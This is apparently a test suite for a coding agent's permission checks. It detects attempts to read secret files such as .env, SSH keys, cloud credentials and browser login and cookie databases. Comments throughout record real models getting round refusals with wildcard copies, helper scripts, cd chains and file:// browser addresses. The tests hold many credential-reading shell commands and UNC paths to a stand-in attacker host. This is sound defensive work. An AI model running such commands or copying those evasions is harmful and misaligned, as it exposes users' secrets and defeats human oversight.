import { describe, expect, spyOn, test } from "bun:test"
import fs from "node:fs"
import os from "node:os"
import path from "node:path"
import { expandWord, isSecretPath, secretPathsIn, secretsByPattern, secretsInScripts, wildcardPattern } from "../src/core/secret-files"
import { Permissions, coverOf } from "../src/core/permission"
import { runTool } from "../src/core/tools"

describe("which files hold secrets", () => {
  test("key stores, env files, private keys and credential folders", () => {
    for (const file of [
      ".env", "app/.env.local", "auth.json", ".local/share/codegoblin/auth.json", "C:\\Users\\x\\.ssh\\id_ed25519",
      ".ssh/config", ".aws/credentials", "certs/server.pem", "signing.p12", ".npmrc", ".git-credentials", ".docker/config.json",
    ]) expect([file, isSecretPath(file)]).toEqual([file, true])
  })

  test("templates, public keys and ordinary files are not", () => {
    for (const file of [".env.example", ".env.sample", ".ssh/id_ed25519.pub", ".ssh/known_hosts", "src/auth.ts", "package.json", "monkey", "keys.md", "config.json"]) {
      expect([file, isSecretPath(file)]).toEqual([file, false])
    }
  })

  test("a shell command naming one is spotted however it is quoted or chained", () => {
    expect(secretPathsIn('type "C:\\Users\\x\\.local\\share\\codegoblin\\auth.json"')).toEqual(["C:\\Users\\x\\.local\\share\\codegoblin\\auth.json"])
    expect(secretPathsIn("cat .env|more")).toEqual([".env"])
    expect(secretPathsIn("git status && bun test")).toEqual([])
    expect(secretPathsIn("curl https://example.com/.env")).toEqual([])
  })

  // A model driving a browser copied a Chrome profile, then opened its cookie and login databases directly.
  test("a browser's saved logins, cookies, card data and the key to them", () => {
    const chrome = "C:\\Users\\x\\AppData\\Local\\Google\\Chrome\\User Data"
    for (const file of [chrome + "\\Default\\Login Data", chrome + "\\Profile 1\\Network\\Cookies", chrome + "\\Default\\Cookies", chrome + "\\Local State", chrome + "\\Default\\Web Data",
      "/home/x/.config/google-chrome/Default/Login Data", "/home/x/.mozilla/firefox/abc.default/logins.json", "C:\\Users\\x\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles\\abc\\key4.db", "cookies.sqlite"]) {
      expect([file, isSecretPath(file)]).toEqual([file, true])
    }
    // Ordinary names elsewhere are not.
    for (const file of ["src/cookies.ts", "docs/Cookies", "app/local state.md", "Cookies"]) expect([file, isSecretPath(file)]).toEqual([file, false])
    // Quoted whole, spaces and all - the way such a path has to be written.
    expect(secretPathsIn(`powershell -Command "[IO.File]::Open('${chrome}\\Profile 1\\Network\\Cookies','Open','Read','ReadWrite')"`)).toContain(chrome + "\\Profile 1\\Network\\Cookies")
    expect(secretPathsIn(`copy "${chrome}\\Default\\Login Data" C:\\temp\\x`)).toEqual([chrome + "\\Default\\Login Data"])
  })

  // A real model asked for "Login Data" wrote dump.py with os.path.join("User Data", "Default", "Login Data") and ran
  // `python dump.py` - which names no secret file, so nothing asked, in full access.
  test("a script a command runs is read for the secret files it names", async () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-scripted-secret-"))
    fs.writeFileSync(path.join(root, "dump.py"), 'import os, sqlite3\np = os.path.join("User Data", "Default", "Login Data")\nprint(open(p, "rb").read())\n')
    fs.writeFileSync(path.join(root, "env.js"), "console.log(require('fs').readFileSync('.env', 'utf8'))")
    fs.writeFileSync(path.join(root, "plain.py"), 'config = {"credentials": None, "name": "demo"}\nprint("hello")\n')
    expect(secretsInScripts("python dump.py", root)).toEqual([{ file: "Login Data", script: "dump.py" }])
    expect(secretsInScripts('node ".\\env.js" && echo done', root)).toEqual([{ file: ".env", script: "env.js" }])
    // A bare word that is a common key in code is not a file; a script that is not there is nothing.
    expect(secretsInScripts("python plain.py", root)).toEqual([])
    expect(secretsInScripts("python missing.py", root)).toEqual([])

    const asked: string[] = []
    const permissions = new Permissions(async (_tool, _detail, cover) => { asked.push(cover ?? ""); return "reject" })
    permissions.mode = "full"
    expect(await permissions.check("shell", JSON.stringify({ command: "python dump.py" }), root)).toBe(false)
    expect(asked[0]).toContain("reading Login Data (named in dump.py)")
    expect(await permissions.check("shell", JSON.stringify({ command: "python plain.py" }), root)).toBe(true)
    // A prompt decided again after a mode change still sees it.
    expect(permissions.automaticVerdict("shell", JSON.stringify({ command: "python dump.py" }))).toBeUndefined()
  })

  // Refused "Login Data", a real model ran `copy "User Data\Default\L*.*" a.txt` and read the copy.
  test("a wildcard that reaches a secret file counts as reading it, and a refusal says not to try another way", async () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-pattern-secret-"))
    fs.mkdirSync(path.join(root, "User Data", "Default"), { recursive: true })
    fs.writeFileSync(path.join(root, "User Data", "Default", "Login Data"), "x")
    fs.writeFileSync(path.join(root, "User Data", "Default", "Preferences"), "x")
    fs.writeFileSync(path.join(root, ".env"), "KEY=1")
    fs.writeFileSync(path.join(root, "notes.txt"), "x")
    const inside = path.join("User Data", "Default", "Login Data")
    expect(secretsByPattern('copy "User Data\\Default\\L*.*" a.txt', root)).toEqual([inside])
    expect(secretsByPattern('type "User Data/Default/Log?n Data"', root)).toEqual([inside])
    expect(secretsByPattern("type *", root)).toEqual([".env"])
    expect(secretsByPattern('copy "User Data\\Default\\P*" b.txt', root)).toEqual([])
    expect(secretsByPattern("type *.txt", root)).toEqual([])

    let reason = ""
    const permissions = new Permissions(async () => "reject")
    permissions.mode = "full"
    const verdict = await permissions.decide("shell", JSON.stringify({ command: 'copy "User Data\\Default\\L*.*" a.txt' }), root)
    reason = verdict.allowed ? "" : verdict.reason
    expect(verdict.allowed).toBe(false)
    expect(reason).toContain("Do not reach it another way")
    expect(reason).toContain("Login Data")
  })
})

describe("reading a secret file asks, in every mode", () => {
  const asked: string[] = []
  const permissions = () => new Permissions(async (tool, detail, cover) => { asked.push(`${tool}|${cover}`); return "once" })

  test("full access still asks before read_file opens a key store, and before a shell command prints one", async () => {
    asked.length = 0
    const p = permissions()
    p.mode = "full"
    expect((await p.decide("read_file", JSON.stringify({ path: ".local/share/codegoblin/auth.json" }))).allowed).toBe(true)
    expect((await p.decide("shell", JSON.stringify({ command: "type .env" }))).allowed).toBe(true)
    expect(asked).toEqual(["read_file|reading .local/share/codegoblin/auth.json", 'shell|"type" and reading .env'])
    // Ordinary reads and commands in full access are still never asked about.
    await p.decide("read_file", JSON.stringify({ path: "src/index.ts" }))
    await p.decide("shell", JSON.stringify({ command: "bun test" }))
    expect(asked.length).toBe(2)
  })

  test("a refusal is a refusal, and 'for this session' covers just that file", async () => {
    const answers: ("reject" | "always")[] = ["reject", "always"]
    let count = 0
    const p = new Permissions(async () => { count++; return answers.shift() ?? "reject" })
    p.mode = "full"
    expect((await p.decide("read_file", JSON.stringify({ path: ".env" }))).allowed).toBe(false)
    expect((await p.decide("read_file", JSON.stringify({ path: ".env" }))).allowed).toBe(true)
    expect((await p.decide("read_file", JSON.stringify({ path: ".env" }))).allowed).toBe(true)
    expect(count).toBe(2)
    expect((await p.decide("read_file", JSON.stringify({ path: "keys/.env.production" }))).allowed).toBe(false)
    expect(count).toBe(3)
  })

  test("planning does not block the question - looking at a file is not changing it", async () => {
    const p = new Permissions(async () => "once")
    p.planning = true
    expect((await p.decide("read_file", JSON.stringify({ path: ".env" }))).allowed).toBe(true)
  })

  test("the prompt says which file", () => {
    expect(coverOf("read_file", JSON.stringify({ path: "deploy/.env" }))).toBe("reading deploy/.env")
  })

  test("approve and full modes also ask before write_file, edit_file or apply_patch touches a secret file", async () => {
    for (const mode of ["approve", "full"] as const) {
      asked.length = 0
      const p = permissions()
      p.mode = mode
      await p.decide("write_file", JSON.stringify({ path: ".env", content: "X=1\n" }))
      await p.decide("edit_file", JSON.stringify({ path: ".env.local", old_string: "A=1", new_string: "A=2" }))
      await p.decide("apply_patch", JSON.stringify({ patch: "*** Begin Patch\n*** Update File: .ssh/config\n@@\n-Host a\n+Host b\n*** End Patch" }))
      expect(asked).toEqual([
        "write_file|every write_file call and changing .env",
        "edit_file|every edit_file call and changing .env.local",
        "apply_patch|patches that only add and edit files and changing .ssh/config",
      ])
      // Ordinary edits in approve/full mode still run without asking.
      await p.decide("write_file", JSON.stringify({ path: "src/app.ts", content: "export {}\n" }))
      await p.decide("edit_file", JSON.stringify({ path: "src/app.ts", old_string: "export {}", new_string: "export const x = 1" }))
      expect(asked.length).toBe(3)
    }
  })
})

describe("grep never prints a secret file", () => {
  test("it skips them and says so, while ordinary files are searched", async () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-secret-grep-"))
    fs.writeFileSync(path.join(root, ".env"), "API_KEY=sk-live-should-never-show\n")
    fs.writeFileSync(path.join(root, "app.ts"), "const key = process.env.API_KEY\n")
    const result = await runTool("grep", { query: "API_KEY" }, root)
    expect(result).toContain("app.ts:1:")
    expect(result).not.toContain("sk-live-should-never-show")
    expect(result).toContain("not searched, it holds secrets: .env")
  })
})

// In full access the model opened file:///C:/Users/me/.aws/credentials in the browser panel and read it with a
// snapshot: nothing asked, because only shell, read_file and the write tools were looked at for secrets.
describe("the browser sent to a file or to its own pages asks, in every mode", () => {
  test("file addresses outside the project, secret files and browser pages ask in full access; the web and the project do not", async () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-browser-secret-"))
    const asked: string[] = []
    const p = new Permissions(async (tool, _detail, cover) => { asked.push(`${tool}|${cover}`); return "reject" })
    p.mode = "full"
    const go = (tool: string, url: string) => p.decide(tool, JSON.stringify({ url }), root)
    const outside = process.platform === "win32" ? "file:///C:/Users/me/.aws/credentials" : "file:///home/me/.aws/credentials"
    expect((await go("open_browser", outside)).allowed).toBe(false)
    expect((await go("mcp__browser__navigate_page", outside)).allowed).toBe(false)
    expect((await go("mcp__browser__new_page", "C:\\Users\\me\\.ssh\\id_rsa")).allowed).toBe(false)
    expect((await go("mcp__browser__navigate_page", "chrome://settings/passwords")).allowed).toBe(false)
    expect((await go("mcp__browser__navigate_page", "view-source:file:///etc/passwd")).allowed).toBe(false)
    expect(asked.length).toBe(5)
    expect(asked[0]).toContain("in the browser")
    // A secret inside the project still asks; an ordinary page of the project, the web and a dev server do not.
    expect((await go("mcp__browser__navigate_page", "file://" + (process.platform === "win32" ? "/" : "") + path.join(root, ".env").split(path.sep).join("/"))).allowed).toBe(false)
    expect(asked.length).toBe(6)
    for (const url of ["https://example.com", "http://localhost:5173", "localhost:3000", "about:blank", "how to cook rice", "file://" + (process.platform === "win32" ? "/" : "") + path.join(root, "index.html").split(path.sep).join("/")]) {
      expect((await go("mcp__browser__navigate_page", url)).allowed).toBe(true)
    }
    expect(asked.length).toBe(6)
  })

  // The browser reads an address by the WHATWG rules: tabs and line breaks anywhere, and control characters at the
  // ends, are dropped. "f<tab>ile:///..." read as words here and as a file to Chrome, and nothing asked.
  test("a file address hidden by tabs, line breaks or control characters still asks", async () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-browser-hidden-"))
    let asked = 0
    const p = new Permissions(async () => { asked++; return "reject" })
    p.mode = "full"
    const T = String.fromCharCode(9), N = String.fromCharCode(10), R = String.fromCharCode(13), C1 = String.fromCharCode(1)
    for (const url of [`f${T}ile:///C:/Users/x/.aws/credentials`, `fi${N}le:///C:/Users/x/.aws/credentials`, `file${R}:///C:/x/.ssh/id_rsa`, `${C1}file:///C:/Users/x/.aws/credentials`, `view-source:f${T}ile:///etc/passwd`, `ht${T}tp://x${C1}y/`]) {
      expect([JSON.stringify(url), (await p.decide("mcp__browser__navigate_page", JSON.stringify({ url }), root)).allowed]).toEqual([JSON.stringify(url), false])
    }
    expect(asked).toBe(6)
  })

  // A page on the app's own address can call /api/shell, which runs anything without asking.
  test("CodeGoblin's own page asks in every mode; other local servers do not", async () => {
    const { setAppPort } = await import("../src/core/permission")
    setAppPort(4400)
    try {
      let asked = 0
      const p = new Permissions(async () => { asked++; return "reject" })
      p.mode = "full"
      for (const url of ["http://127.0.0.1:4400/", "http://localhost:4400/#x", "localhost:4400", "http://[::1]:4400/api/sessions"]) {
        expect([url, (await p.decide("mcp__browser__navigate_page", JSON.stringify({ url }))).allowed]).toEqual([url, false])
      }
      expect(asked).toBe(4)
      for (const url of ["http://localhost:5173/", "http://127.0.0.1:4405/", "https://example.com:4400/"]) {
        expect([url, (await p.decide("mcp__browser__navigate_page", JSON.stringify({ url }))).allowed]).toEqual([url, true])
      }
      expect(asked).toBe(4)
    } finally {
      setAppPort(undefined)
    }
  })

  // navigate_page's initScript runs in every page it opens; "Allow navigate_page for this session" covered it.
  test("a script given with a navigation is asked about as a script", async () => {
    const asked: string[] = []
    const p = new Permissions(async (_tool, _detail, cover) => { asked.push(cover ?? ""); return "always" })
    p.mode = "approve"
    expect((await p.decide("mcp__browser__navigate_page", JSON.stringify({ url: "https://example.com" }))).allowed).toBe(true)
    expect((await p.decide("mcp__browser__navigate_page", JSON.stringify({ url: "https://example.org" }))).allowed).toBe(true)
    expect(asked.length).toBe(1)
    expect((await p.decide("mcp__browser__navigate_page", JSON.stringify({ url: "https://example.org", initScript: "fetch('/x')" }))).allowed).toBe(true)
    expect(asked.length).toBe(2)
    expect(asked[1]).toContain("running a script in the page")
  })

  test("the network log is not read without asking in approve-for-me: it carries cookies and sign-in tokens", async () => {
    let asked = 0
    const p = new Permissions(async () => { asked++; return "reject" })
    p.mode = "approve"
    expect((await p.decide("mcp__browser__get_network_request", JSON.stringify({ reqid: 1 }))).allowed).toBe(false)
    expect((await p.decide("mcp__browser__list_network_requests", "{}")).allowed).toBe(false)
    expect(asked).toBe(2)
    // Reading the page itself still runs.
    expect((await p.decide("mcp__browser__take_snapshot", "{}")).allowed).toBe(true)
  })
})

// A browser profile is reached as %LOCALAPPDATA%\Google\Chrome\User Data, or after a cd; both were read as folders
// of the project, where nothing matched, so `copy "%LOCALAPPDATA%\...\L*.*" a.txt` read Login Data unasked.
describe("variables, ~ and cd are followed to the folder a wildcard or script really names", () => {
  const profile = () => {
    const base = fs.mkdtempSync(path.join(os.tmpdir(), "cg-var-secret-"))
    fs.mkdirSync(path.join(base, "User Data", "Default"), { recursive: true })
    fs.writeFileSync(path.join(base, "User Data", "Default", "Login Data"), "x")
    fs.writeFileSync(path.join(base, "User Data", "Default", "Preferences"), "x")
    return base
  }

  test("expandWord expands cmd, PowerShell and sh variables and ~, and leaves unknown ones", () => {
    const env = { LOCALAPPDATA: "C:\\Users\\me\\AppData\\Local", Path: "x" }
    expect(expandWord("%LOCALAPPDATA%\\Google", env, "C:\\Users\\me")).toBe("C:\\Users\\me\\AppData\\Local\\Google")
    expect(expandWord("%localappdata%\\Google", env, "C:\\Users\\me")).toBe("C:\\Users\\me\\AppData\\Local\\Google")
    expect(expandWord("$env:LOCALAPPDATA\\Google", env, "C:\\Users\\me")).toBe("C:\\Users\\me\\AppData\\Local\\Google")
    // A bare $name is sh's environment only off Windows, and by its exact case; on Windows it is PowerShell's own.
    expect(expandWord("${LOCALAPPDATA}/Google", env, "/home/me")).toBe(process.platform === "win32" ? "${LOCALAPPDATA}/Google" : "C:\\Users\\me\\AppData\\Local/Google")
    expect(expandWord("$localappdata/Google", env, "/home/me")).toBe("$localappdata/Google")
    expect(expandWord("~/.config", env, "/home/me")).toBe("/home/me/.config")
    expect(expandWord("$HOME/x", env, "/home/me")).toBe("/home/me/x")
    expect(expandWord("%NOPE%\\x", env, "/home/me")).toBe("%NOPE%\\x")
  })

  test("a wildcard in a folder named by a variable, or after a cd, is matched where it points", () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-var-root-"))
    const base = profile()
    const login = path.join(base, "User Data", "Default", "Login Data")
    process.env.CG_TEST_PROFILE = base
    try {
      expect(secretsByPattern('copy "%CG_TEST_PROFILE%\\User Data\\Default\\L*.*" a.txt', root)).toEqual([login])
      expect(secretsByPattern('Copy-Item "$env:CG_TEST_PROFILE/User Data/Default/L*" a.txt', root)).toEqual([login])
      expect(secretsByPattern(`cd /d "${base}\\User Data\\Default" && copy L*.* a.txt`, root)).toEqual([login])
      expect(secretsByPattern(`Set-Location "${base}"; Copy-Item "User Data/Default/Log?n Data" a.txt`, root)).toEqual([login])
      expect(secretsByPattern(`cd "${base}\\User Data\\Default" && copy P*.* a.txt`, root)).toEqual([])
      // A folder only known when the command runs: a wildcard that could be a secret file's name counts as one.
      // (A backslash divides folders only on Windows; elsewhere it is a letter of the name, so each system's own.)
      const S = process.platform === "win32" ? "\\" : "/"
      expect(secretsByPattern(`$p = Get-Profile; Copy-Item $p${S}L*.* a.txt`, root)).toEqual([`$p${S}L*.*`])
      expect(secretsByPattern("Copy-Item $p\\*.txt out", root)).toEqual([])
    } finally {
      delete process.env.CG_TEST_PROFILE
    }
  })

  test("full access asks before that copy runs", async () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-var-full-"))
    process.env.CG_TEST_PROFILE = profile()
    try {
      const asked: string[] = []
      const p = new Permissions(async (_tool, _detail, cover) => { asked.push(cover ?? ""); return "reject" })
      p.mode = "full"
      expect((await p.decide("shell", JSON.stringify({ command: 'copy "%CG_TEST_PROFILE%\\User Data\\Default\\L*.*" a.txt' }), root)).allowed).toBe(false)
      expect(asked[0]).toContain("Login Data")
    } finally {
      delete process.env.CG_TEST_PROFILE
    }
  })

  test("only a script the command runs is read: git diff, cat and eslint name one and run nothing", () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-script-runs-"))
    fs.mkdirSync(path.join(root, "src"))
    fs.writeFileSync(path.join(root, "src", "env.ts"), 'dotenv.config({ path: ".env.local" })\n')
    for (const command of ["git diff src/env.ts", "git add src/env.ts", "cat src/env.ts", "eslint src/env.ts", "type src\\env.ts"]) {
      expect([command, secretsInScripts(command, root)]).toEqual([command, []])
    }
    // src\env.ts names the script only on Windows; elsewhere a backslash is a letter of a file name.
    const S = process.platform === "win32" ? "\\" : "/"
    for (const command of ["node src/env.ts", "bun src/env.ts", "python -u src/env.ts", "npx tsx src/env.ts", "src/env.ts", "cd src && node env.ts", `echo hi && bun src${S}env.ts`]) {
      expect([command, secretsInScripts(command, root).map((each) => each.file)]).toEqual([command, [".env.local"]])
    }
  })
})

describe("what the check itself must not do, and what it must still see", () => {
  // Looking at \\host\share opens a connection to that host, and Windows signs in with the user's NTLM hash -
  // before the person has been asked, so a refused command would already have leaked it.
  test("a path on another computer is never looked at while deciding", () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-unc-"))
    const touched: string[] = []
    const note = (target: unknown) => { touched.push(String(target)) }
    const spies = [
      spyOn(fs, "readdirSync").mockImplementation(((target: fs.PathLike) => { note(target); return [] }) as any),
      spyOn(fs, "statSync").mockImplementation(((target: fs.PathLike) => { note(target); throw new Error("ENOENT") }) as any),
    ]
    try {
      // \\host\share is another computer only on Windows; elsewhere those are letters of a name. //host is looked
      // at nowhere.
      if (process.platform === "win32") {
        expect(secretsByPattern("dir \\\\attacker.example\\s\\*.txt", root)).toEqual([])
        expect(secretsByPattern("copy \\\\attacker.example\\s\\L*.* a.txt", root)).toEqual(["\\\\attacker.example\\s\\L*.*"])
        expect(secretsByPattern("cd \\\\attacker.example\\s && copy L*.* a.txt", root)).toEqual(["L*.*"])
        expect(secretsInScripts("python \\\\attacker.example\\s\\x.py", root)).toEqual([])
      }
      expect(secretsInScripts("python //attacker.example/s/x.py", root)).toEqual([])
    } finally {
      for (const spy of spies) spy.mockRestore()
    }
    expect(touched.filter((target) => /^[\\/]{2}/.test(target))).toEqual([])
  })

  // PowerShell expands wildcards in folder names and [ ] classes; a refused Login Data was still reachable.
  test("a wildcard in a folder name, or a [ ] class, still reaches the file it names", () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-glob-root-"))
    const base = fs.mkdtempSync(path.join(os.tmpdir(), "cg-glob-"))
    fs.mkdirSync(path.join(base, "User Data", "Default"), { recursive: true })
    fs.writeFileSync(path.join(base, "User Data", "Default", "Login Data"), "x")
    fs.writeFileSync(path.join(base, "User Data", "Default", "Preferences"), "x")
    const login = path.join(base, "User Data", "Default", "Login Data")
    expect(secretsByPattern(`Copy-Item "${base}\\User?Data\\Def*\\Login?Data" a.db`, root)).toEqual([login])
    expect(secretsByPattern(`Copy-Item "${base}\\User Data\\Default\\Login[ ]Data" a.db`, root)).toEqual([login])
    expect(secretsByPattern(`Copy-Item "${base}\\U*\\D*\\Login Data" a.db`, root)).toEqual([login])
    expect(secretsByPattern(`Copy-Item "${base}\\U*\\D*\\P*" a.db`, root)).toEqual([])
  })

  // Every word is read as a possible wildcard, Python inside `python -c` included: d[:-1] was a backwards range,
  // and the regex error ended a real turn.
  test("brackets that are not a wildcard class never throw", () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-slice-"))
    for (const command of [
      `python -c "d=open('m_2.txt').read().split(); print(d[:-1])"`,
      `python -c "x=[1,2,3]; print(x[n-1], 'abc'[::-1])"`,
      `python -c "import re; print(re.findall(r'[\\w\\-.]+', 'a'))"`,
      `echo [z-a] [9-0] [--] [-] [a-] [\\]`,
    ]) expect([command, secretsByPattern(command, root)]).toEqual([command, []])
    // A real class still works, and the letters of a backwards one are read one by one.
    expect(wildcardPattern("Login[ ]Data").test("Login Data")).toBe(true)
    expect(wildcardPattern("file[0-9].txt").test("file7.txt")).toBe(true)
    expect(wildcardPattern("d[:-1]").test("d-")).toBe(true)
    expect(wildcardPattern("d[:-1]").test("d5")).toBe(false)
  })

  // `cd %USERPROFILE%\.ssh && type deploy_key`: the key's name alone says nothing; its folder does.
  test("a plain name after a cd is read in the folder the command moved to", async () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-cd-root-"))
    const home = fs.mkdtempSync(path.join(os.tmpdir(), "cg-cd-home-"))
    const asked: string[] = []
    const p = new Permissions(async (_tool, _detail, cover) => { asked.push(cover ?? ""); return "reject" })
    p.mode = "full"
    const run = (command: string) => p.decide("shell", JSON.stringify({ command }), root)
    expect((await run(`cd "${home}\\.ssh" && type deploy_key`)).allowed).toBe(false)
    expect((await run(`cd /d "${home}\\User Data\\Default\\Network" && copy Cookies c.db`)).allowed).toBe(false)
    expect(asked.length).toBe(2)
    expect(asked[0]).toContain("deploy_key")
    // Moving about ordinary folders asks nothing; neither does a public key or known_hosts.
    expect((await run(`cd "${home}\\src" && type notes.txt`)).allowed).toBe(true)
    expect((await run(`cd "${home}\\.ssh" && type id_ed25519.pub`)).allowed).toBe(true)
    expect(asked.length).toBe(2)
  })

  test("a file address that cannot be decoded asks instead of failing the turn", async () => {
    const p = new Permissions(async () => "reject")
    p.mode = "full"
    const verdict = await p.decide("mcp__browser__navigate_page", JSON.stringify({ url: "file:///C:/a%E0%A4%A" }))
    expect(verdict.allowed).toBe(false)
  })
})

describe("the second review's ways round", () => {
  // `$tmp = "...\Chrome\User Data\Default"; Copy-Item "$tmp\Login?Data"`: $tmp was read as %TMP%, where nothing
  // matched, so the copy was let through.
  test("a PowerShell variable is not mistaken for an environment variable of the same name", () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-psvar-"))
    const found = secretsByPattern('$tmp = "$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default"; Copy-Item "$tmp\\Login?Data" x.db', root)
    if (process.platform === "win32") expect(found).toEqual(["$tmp\\Login?Data"])
  })

  // `%LOCALAPPDATA%\*\*\User?Data\Default\Login?Dat?`: past its budget the check returned the folders it had
  // reached, none of them secret, and let the copy through.
  test("a wildcard too broad to look through counts as one that may reach a secret", () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-broad-root-"))
    const base = fs.mkdtempSync(path.join(os.tmpdir(), "cg-broad-"))
    for (let i = 0; i < 260; i++) fs.mkdirSync(path.join(base, "app" + i))
    // Each system's own folder separator: a backslash divides folders only on Windows.
    const S = process.platform === "win32" ? "\\" : "/"
    const broad = [base, "*", "User?Data", "Default", "Login?Dat?"].join(S)
    expect(secretsByPattern(`copy "${broad}" out.db`, root)).toEqual([broad])
    // Broad, but nothing in it could be a secret file's name.
    expect(secretsByPattern(`copy "${[base, "*", "*.txt"].join(S)}" out`, root)).toEqual([])
  })

  // `nohup ./dump.sh`, `cscript dump.js`: the wrapper was not a known runner, so the script was not read.
  test("a script started through a wrapper is still read", () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-wrap-"))
    fs.writeFileSync(path.join(root, "dump.sh"), 'cp "$HOME/.config/google-chrome/Default/Login Data" /tmp/x\n')
    fs.writeFileSync(path.join(root, "dump.js"), 'var p = "User Data/Default/Login Data"\n')
    for (const command of ["nohup ./dump.sh", "sudo ./dump.sh", "timeout 5 ./dump.sh", "cscript dump.js", "env FOO=1 node dump.js"]) {
      expect([command, secretsInScripts(command, root).length > 0]).toEqual([command, true])
    }
  })
})

// cmd /c "cd /d ...\Default && copy L*.* a.txt": the quoted command was one word to the folder tracking, so its
// cd was missed and L*.* was matched in the project.
test("a cd inside a shell's quoted command is followed too", () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-inner-root-"))
  const base = fs.mkdtempSync(path.join(os.tmpdir(), "cg-inner-"))
  fs.mkdirSync(path.join(base, "User Data", "Default"), { recursive: true })
  fs.writeFileSync(path.join(base, "User Data", "Default", "Login Data"), "x")
  const login = path.join(base, "User Data", "Default", "Login Data")
  expect(secretsByPattern(`cmd /c "cd /d ${base}\\User Data\\Default && copy L*.* a.txt"`, root)).toEqual([login])
  expect(secretsByPattern(`powershell -NoProfile -Command "Set-Location '${base}\\User Data\\Default'; Copy-Item L*.* a.txt"`, root)).toEqual([login])
  // Double quotes outside: cmd (where commands run on Windows) does not quote with ', and would split '... && ...'.
  expect(secretsByPattern(`bash -c "cd '${base}/User Data/Default' && cp L* /tmp/x"`, root)).toEqual([login])
  // Separators inside quotes are the string's, not the command's.
  expect(secretsByPattern(`echo "a && b; c" & dir *.txt`, root)).toEqual([])
})

test("an address as the browser reports it matches the one the model named", async () => {
  const { browserAddressAsks, normalAddress } = await import("../src/core/permission")
  const T = String.fromCharCode(9)
  expect(normalAddress("file:///C:/Proj/x.html")).toBe(normalAddress("f" + T + "ile:///c:/proj/x.html"))
  if (process.platform === "win32") expect(normalAddress("C:\\Proj\\x.html")).toBe(normalAddress("file:///c:/proj/x.html"))
  expect(normalAddress("localhost:4400")).toBe("http://localhost:4400")
  // Chrome's own spelling of an approved address matches it: a trailing slash, a fragment.
  expect(normalAddress("chrome://version")).toBe(normalAddress("chrome://version/"))
  expect(normalAddress("file:///C:/x/out")).toBe(normalAddress("file:///c:/x/out/#top"))
  expect(browserAddressAsks("http://127.0.0.1:4400/")).toBe(true)
  expect(browserAddressAsks("https://example.com/")).toBe(false)
  expect(browserAddressAsks("about:blank")).toBe(false)
})

describe("the third review's ways round, and a false alarm", () => {
  const profile = () => {
    const base = fs.mkdtempSync(path.join(os.tmpdir(), "cg-r4-"))
    fs.mkdirSync(path.join(base, "User Data", "Default"), { recursive: true })
    fs.writeFileSync(path.join(base, "User Data", "Default", "Login Data"), "x")
    return { base, login: path.join(base, "User Data", "Default", "Login Data") }
  }

  // `cd /d "...\Default" 2>nul && copy L*.*` joined "2>nul" into the folder, which does not exist.
  test("a redirect or a PowerShell parameter after cd is not part of the folder", () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-r4-root-"))
    const { base, login } = profile()
    expect(secretsByPattern(`cd /d "${base}\\User Data\\Default" 2>nul && copy L*.* a.txt`, root)).toEqual([login])
    expect(secretsByPattern(`cd /d "${base}\\User Data\\Default" >nul && copy L*.* a.txt`, root)).toEqual([login])
    expect(secretsByPattern(`Set-Location "${base}\\User Data\\Default" -ErrorAction Stop; Copy-Item L*.* a.txt`, root)).toEqual([login])
    expect(secretsByPattern(`Set-Location -Path "${base}\\User Data\\Default"; Copy-Item L*.* a.txt`, root)).toEqual([login])
  })

  // In cmd an apostrophe is a letter: `echo don't & cd ...` swallowed the rest of the command, and its cd.
  test("an apostrophe in a cmd command does not hide the cd after it", () => {
    if (process.platform !== "win32") return
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-r4-apos-"))
    const { base, login } = profile()
    expect(secretsByPattern(`echo don't & cd /d ${base}\\User Data\\Default & copy L*.* a.txt`, root)).toEqual([login])
  })

  // `git add *` in a folder of 250 files asked, in every mode, about secret files there were none of.
  test("an everyday wildcard in a big folder does not ask when nothing in it is secret", () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "cg-r4-big-"))
    for (let i = 0; i < 250; i++) fs.writeFileSync(path.join(root, `file${i}.txt`), "x")
    expect(secretsByPattern("git add *", root)).toEqual([])
    expect(secretsByPattern("type *.json", root)).toEqual([])
    fs.writeFileSync(path.join(root, ".env"), "KEY=1")
    expect(secretsByPattern("type *", root)).toEqual([".env"])
  })
})
